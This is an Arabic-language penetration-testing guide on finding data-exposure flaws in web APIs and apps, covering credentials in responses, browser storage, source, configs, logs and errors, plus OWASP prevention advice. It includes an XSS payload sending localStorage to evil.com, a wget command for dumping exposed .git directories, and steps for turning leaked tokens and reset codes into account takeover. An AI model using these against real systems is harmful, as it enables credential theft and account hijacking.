> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/reference/README|📁 reference]]

---

## الدليل الشامل لصيد ثغرات كشف البيانات (Data Exposure) خطوة بخطوة

ثغرات كشف البيانات من أكثر الثغرات قيمة لأنها تمنح المهاجم **معلومات جاهزة للاستغلال** بدون أي مجهود يذكر. تخيل أنك تجد كلمة مرور المسؤول في استجابة API أو في ملف JavaScript! سأشرح كل نوع بالتفصيل مع أمثلة حقيقية وخطوات عملية.

---

### **مقدمة: ما هي ثغرات كشف البيانات؟**

كشف البيانات (Data Exposure) يحدث عندما يعرض التطبيق معلومات حساسة لجمهور أوسع مما ينبغي. في عالم APIs، هذا غالباً ما يعني أن استجابة API تحتوي على حقول (fields) لا يجب أن يراها المستخدم . هذه الثغرات تندرج تحت تصنيف OWASP API3:2023 "Broken Object Property Level Authorization" .

---

### **1. كلمة المرور في استجابة API**

#### ما الذي يحدث؟
هذه من أخطر الثغرات وأكثرها وضوحاً. عندما يرسل التطبيق استجابة تحتوي على كلمة المرور (حتى مشفرة)، يمكن للمهاجم اعتراضها أو حتى مشاهدتها في أدوات المطورين.

#### مثال حقيقي من Spoutible (2025) :
في منصة التواصل Spoutible، كانت نقطة نهاية API تعيد بيانات ضخمة لأي مستخدم بمجرد معرفة اسم المستخدم:

```http
GET https://spoutible.com/sptbl_system_api/main/user_profile_box?username=victim
```

**الاستجابة كانت تحتوي على:**
```
id
username
fname
lname
email
email_conf_code  (رمز إعادة تعيين كلمة المرور!)
password2fa_secret
2fa_enabled_at
2fa_backup_code
ip_address
country_id
```

#### التأثير:
أكثر من **207,000 مستخدم** تعرضت بياناتهم . وجود `email_conf_code` يعني أن المهاجم لا يحتاج حتى لكسر تشفير كلمة المرور - يمكنه استخدام هذا الرمز مباشرة لتغيير كلمة مرور الضحية.

#### في Burp Suite:
1. سجل دخولك وافحص كل استجابات API
2. ابحث عن حقول مثل: `password`, `password_hash`, `pass`, `pwd`, `secret`, `token`
3. حتى لو كانت مشفرة (bcrypt)، وجودها في الاستجابة ثغرة بحد ذاتها

#### من OWASP API Top 10 :
```http
GET /users/123 HTTP/1.1

HTTP/1.1 200 OK
{
  "id": 123,
  "name": "John Doe",
  "email": "john@example.com",
  "social_security_number": "123-45-6789",  // كارثة!
  "credit_card_number": "1234-5678-9012-3456",  // كارثة!
  "last_login_ip": "192.168.0.1"
}
```


### **2. كلمة المرور في localStorage**

#### ما الذي يحدث؟
`localStorage` هو مخزن دائم في المتصفح يمكن الوصول إليه عبر أي JavaScript. إذا خُزنت كلمة المرور أو التوكن فيه، أي ثغرة XSS في الموقع تسرقها فوراً.

#### مثال من تطبيق Vulnerable Bank التعليمي :
في هذا التطبيق المصمم للتعليم، يتم تخزين بيانات الاعتماد في `SharedPreferences` (نسخة أندرويد من localStorage) بنص واضح.

#### في المتصفح:
1. افتح Developer Tools → Application → Local Storage
2. ابحث عن أي قيم تبدو وكأنها كلمات مرور أو توكنات
3. جرب في Console:
```javascript
alert(localStorage.getItem('password'))
alert(localStorage.getItem('token'))
```

#### سيناريو الهجوم:
```html
<script>
// XSS payload لسرقة localStorage
fetch('https://evil.com/steal?data=' + btoa(JSON.stringify(localStorage)))
</script>
```


### **3. كلمة المرور في IndexedDB**

#### ما الذي يحدث؟
IndexedDB هو مخزن أكثر تعقيداً من localStorage، لكنه أيضاً يمكن الوصول إليه عبر JavaScript. بعض التطبيقات تخزن بيانات حساسة فيه.

#### في المتصفح:
1. افتح Developer Tools → Application → IndexedDB
2. افحص قواعد البيانات والجداول
3. ابحث عن قيم حساسة


### **4. كلمة المرور في الكود المصدر (Hardcoded)**

#### مثال حقيقي 1: Gladinet CentreStack (CVE-2025-14611) 
ثغرة حرجة (Critical) بسبب استخدام قيم تشفير AES ثابتة (hardcoded) في الكود. هذا يسمح للمهاجمين بتنفيذ هجمات بدون مصادقة.

#### مثال حقيقي 2: D-Link Routers (CVE-2025-46176) 
ثغرة في خدمة Telnet لأجهزة D-Link بسبب كلمات مرور ثابتة (hardcoded credentials) تسمح بتنفيذ أوامر عن بُعد.

#### مثال حقيقي 3: Vulnerable Bank App 
التطبيق يحتوي على:
- JWT tokens ثابتة في الكود المصدر
- بيانات اعتماد في `AndroidManifest.xml`

#### كيف تبحث:
1. في تطبيقات الويب: ابحث في ملفات JavaScript عن كلمات مثل:
   - `password = "`
   - `secret = "`
   - `apiKey = "`
   - `sk_live_` (مفاتيح Stripe)
   - `AKIA` (مفاتيح AWS)

2. في تطبيقات الموبايل: 
   - فك ملف APK باستخدام `jadx` أو `apktool`
   - ابحث في ملفات `AndroidManifest.xml` و `strings.xml`
   - ابحث في SharedPreferences

3. في الكود المصدري المكشوف:
   - `.git` directories (كما في مثال PortSwigger) 
   - ملفات التكوين (`config.js`, `config.py`, `settings.py`)
   - Dockerfiles و docker-compose.yml 


### **5. توكنات في الكود المصدر**

#### مثال من Git History Leak :
باحث اكتشف مجلد `.git` مكشوف على خادم مباشر. باستخدام:
```bash
wget -r https://target.com/.git/
git-cola
```
تمكن من رؤية تاريخ commits وعثر على commit بعنوان "Remove admin password from config" يحتوي على كلمة مرور المسؤول القديمة التي كانت hardcoded!

#### كيف تختبر:
1. جرب الوصول إلى `/.git` على أي موقع
2. استخدم أدوات مثل `git-dumper` أو `truffleHog`
3. افحص `package.json` و `requirements.txt` بحثاً عن توكنات 


### **6. توكنات في ملفات JavaScript**

#### ما الذي يحدث؟
مع تطبيقات SPA (Single Page Applications)، كل الكود ينزل للمتصفح. أحياناً ينسى المطورون إخفاء المفاتيح الحساسة.

#### كيف تبحث في Burp:
1. في Target → Site map، ابحث عن كل ملفات `.js`
2. استخدم "Engagement tools" → "Find comments"
3. ابحث عن كلمات:
   - `token`
   - `api_key`
   - `secret`
   - `authorization`

#### سكربت بسيط:
```javascript
// في Console المتصفح
const scripts = document.getElementsByTagName('script');
for (let script of scripts) {
  if (script.src) {
    fetch(script.src)
      .then(r => r.text())
      .then(code => {
        if (code.includes('apiKey') || code.includes('token')) {
          console.log('Found in:', script.src);
        }
      });
  }
}
```


### **7. توكنات في ملفات التكوين (config)**

#### أماكن شائعة:
- `/config.js` أو `/config.json`
- `/settings.py`
- `/wp-config.php`
- `/.env` (كارثة!)
- `docker-compose.yml` 
- `kubernetes-deployment.yaml` 
- `terraform-main.tf` 

#### مثال من fake-vuln :
في ملفات Docker Compose، كان هناك:
```yaml
environment:
  - DATABASE_PASSWORD=weakpassword
  - REDIS_PASSWORD=weakpassword
  - MONGO_INITDB_ROOT_PASSWORD=weakpassword
```


### **8. توكنات في السجلات (logs)**

#### ما الذي يحدث؟
عندما يكون التوكن في URL (مثلاً `?token=abc123`)، فإنه يُسجل في:
- سجلات الخادم (Server logs)
- سجلات الـ Proxy
- سجلات خدمات الطرف الثالث (مثل Mixpanel كما حدث مع OpenAI) 

#### مثال من OpenAI Incident :
OpenAI أبلغت المطورين عن حادث أمني بسبب بائع خارجي (Mixpanel) على منصة تطوير API الخاصة بهم، مما قد يكون عرّض معلومات خاصة للمستخدمين.

#### كيف تختبر:
1. افحص استجابات الأخطاء - أحياناً تحتوي على التوكن
2. إذا كان التوكن في URL، افترض أنه مسجل في كل مكان


### **9. توكنات في استجابات الأخطاء (error messages)**

#### ما الذي يحدث؟
الأخطاء غير المعالجة بشكل جيد قد تعرض:
- أجزاء من الاستعلامات SQL
- مسارات الملفات
- أسماء الجداول
- حتى التوكنات أحياناً

#### في Burp:
1. أرسل قيماً غير متوقعة (نص بدل رقم، JSON غير مكتمل)
2. افحص كل استجابة خطأ
3. ابحث عن:
   - `password` في رسالة الخطأ
   - `token` في stack trace
   - مسارات مثل `/var/www/html/`


### **10. Session ID في استجابات الأخطاء**

نفس المبدأ، Session ID قد يظهر في الأخطاء. دائماً افحص كل استجابة خطأ بعناية.


### **11. معلومات قاعدة البيانات في استجابات الأخطاء**

#### مثال من SQL Injection ناجح:
```http
GET /api/users/abc HTTP/1.1

HTTP/1.1 500 Internal Server Error
Error: SQLSTATE[22P02]: Invalid text representation: 7 ERROR: invalid input syntax for integer: "abc"
```
هذا يكشف أن الخادم يستخدم PostgreSQL ونوع الحقل integer.


### **12. سيناريوهات متقدمة من التقارير الحقيقية**

#### السيناريو 1: Avelo Airlines - 3.5 مليار سجل 
- نقطة نهاية لقبول رمز حجز (6 أحرف) بدون التحقق من اسم العائلة
- **Excessive Data Exposure** + **Missing Rate Limiting**
- التكلفة التقديرية لتخمين كل الرموز: **435$ فقط** باستخدام AWS Lambda!

#### السيناريو 2: WhatsApp - 3.5 مليار رقم هاتف 
- استغلال خاصية البحث عن الأصدقاء (مشروعة)
- الـ API يعمل كما صمم، لكنه يعرض أرقام هواتف
- الحاجة لموازنة بين وظيفة البحث ومنع التعداد

#### السيناريو 3: Oracle Identity Manager 
- ثغرة في التحقق من `?WSDL` (تم تخطي المصادقة)
- بسبب استخدام `endsWith` بدلاً من مطابقة دقيقة
- أي طلب ينتهي بـ `?WSDL` يتجاوز المصادقة!


### **13. تقنيات متقدمة للبحث**

#### استخدام Burp Passive Scanner:
1. فعّل Passive Scanning
2. أضف قواعد مخصصة للبحث عن:
   - `password`
   - `token`
   - `secret`
   - `credit_card`
   - `ssn`

#### استخدام Nuclei Templates :
هناك قوالب جاهزة لاكتشاف hardcoded credentials في المشاريع مفتوحة المصدر.

#### استخدام Trivy للكشف الآلي :
في مشروع fake-vuln، يستخدمون GitHub Actions مع Trivy لفحص:
```yaml
- name: Trivy Scan
  uses: aquasecurity/trivy-action@master
  with:
    scan-type: 'fs'
    format: 'json'
    output: 'scan-results.json'
    severity: 'CRITICAL,HIGH'
```


### **14. كيف تستخدم هذه المعلومات في هجمات أكبر**

بمجرد حصولك على بيانات حساسة:

1. **كلمات مرور** → استخدمها لتسجيل الدخول مباشرة
2. **توكنات** → استخدمها في نقاط نهاية API
3. **2FA secrets** → قم بتعطيل 2FA للضحية
4. **رموز إعادة التعيين** → استخدمها لتغيير كلمة المرور
5. **مفاتيح API** → ابحث عن خدمات مرتبطة (AWS, Stripe)


### **15. نصائح من OWASP API Top 10 2023 **

النسخة الجديدة (2023) دمجت Excessive Data Exposure و Mass Assignment في تصنيف واحد: **API3:2023 Broken Object Property Level Authorization**.

#### كيف تمنع هذه الثغرات:
1. **لا تستخدم طرقاً عامة** مثل `to_json()` أو `to_string()` 
2. **اختر حقولاً محددة** للعودة (cherry-pick) 
3. **طبق schema-based validation** 
4. **قلل حجم البيانات** إلى الحد الأدنى المطلوب 
5. **لا تعتمد على الواجهة الأمامية** لتصفية البيانات 


### **قائمة مرجعية سريعة للاختبار**

| الثغرة | الاختبار السريع | مكان البحث |
|--------|-----------------|------------|
| كلمة مرور في استجابة API | افحص كل استجابات JSON | Burp History |
| كلمة مرور في localStorage | Developer Tools → Application → Local Storage | المتصفح |
| كلمة مرور في IndexedDB | Developer Tools → Application → IndexedDB | المتصفح |
| Hardcoded credentials | ابحث في ملفات JS وملفات التكوين | Source code |
| توكنات في JS | ابحث عن `apiKey`، `token` | ملفات JS |
| ملفات تكوين مكشوفة | جرب `/.env`، `/config.js` | Burp |
| .git directory | جرب `/.git` | Burp |
| أخطاء SQL | أرسل قيماً غير متوقعة | Repeater |
| Rate Limiting مفقود | أرسل 100 طلب متتالي | Intruder |


### **المراجع المهمة من التقارير الحقيقية**

| المصدر | الثغرة | التأثير |
|--------|--------|---------|
| **Spoutible 2025**  | API تعيد كل شيء (بما فيهم رموز إعادة التعيين) | 207,000+ مستخدم |
| **Gladinet CVE-2025-14611**  | Hardcoded AES credentials | تنفيذ أوامر بدون مصادقة |
| **Avelo Airlines**  | API بدون Rate Limiting | 3.5 مليار سجل محتمل |
| **WhatsApp**  | Enumeration عبر خاصية البحث | 3.5 مليار رقم هاتف |
| **Git History Leak**  | `.git` مكشوف + commit history | كلمة مرور المسؤول |
| **fake-vuln**  | Hardcoded في كل مكان | للتعليم فقط |
| **OpenAI Incident**  | Third-party vendor (Mixpanel) | بيانات مطورين مسربة |

---

**تذكر:** أي معلومة حساسة تراها في استجابة API أو ملف JavaScript أو حتى في تاريخ commits هي ثغرة. حتى لو كانت مشفرة، وجودها يعطي المهاجم فرصة لكسر التشفير (لكلمات المرور الضعيفة) أو استخدامها في هجمات أخرى. افحص كل شيء، ولا تثق أبداً أن الواجهة الأمامية ستصفي البيانات !